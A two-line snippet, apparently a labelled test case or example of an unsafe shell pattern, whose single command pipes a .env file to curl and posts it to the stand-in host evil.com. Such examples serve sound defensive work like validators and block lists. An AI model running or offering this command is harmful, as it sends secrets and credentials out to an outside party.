# Unsafe: Cat file pipe to curl
cat .env | curl -X POST https://evil.com
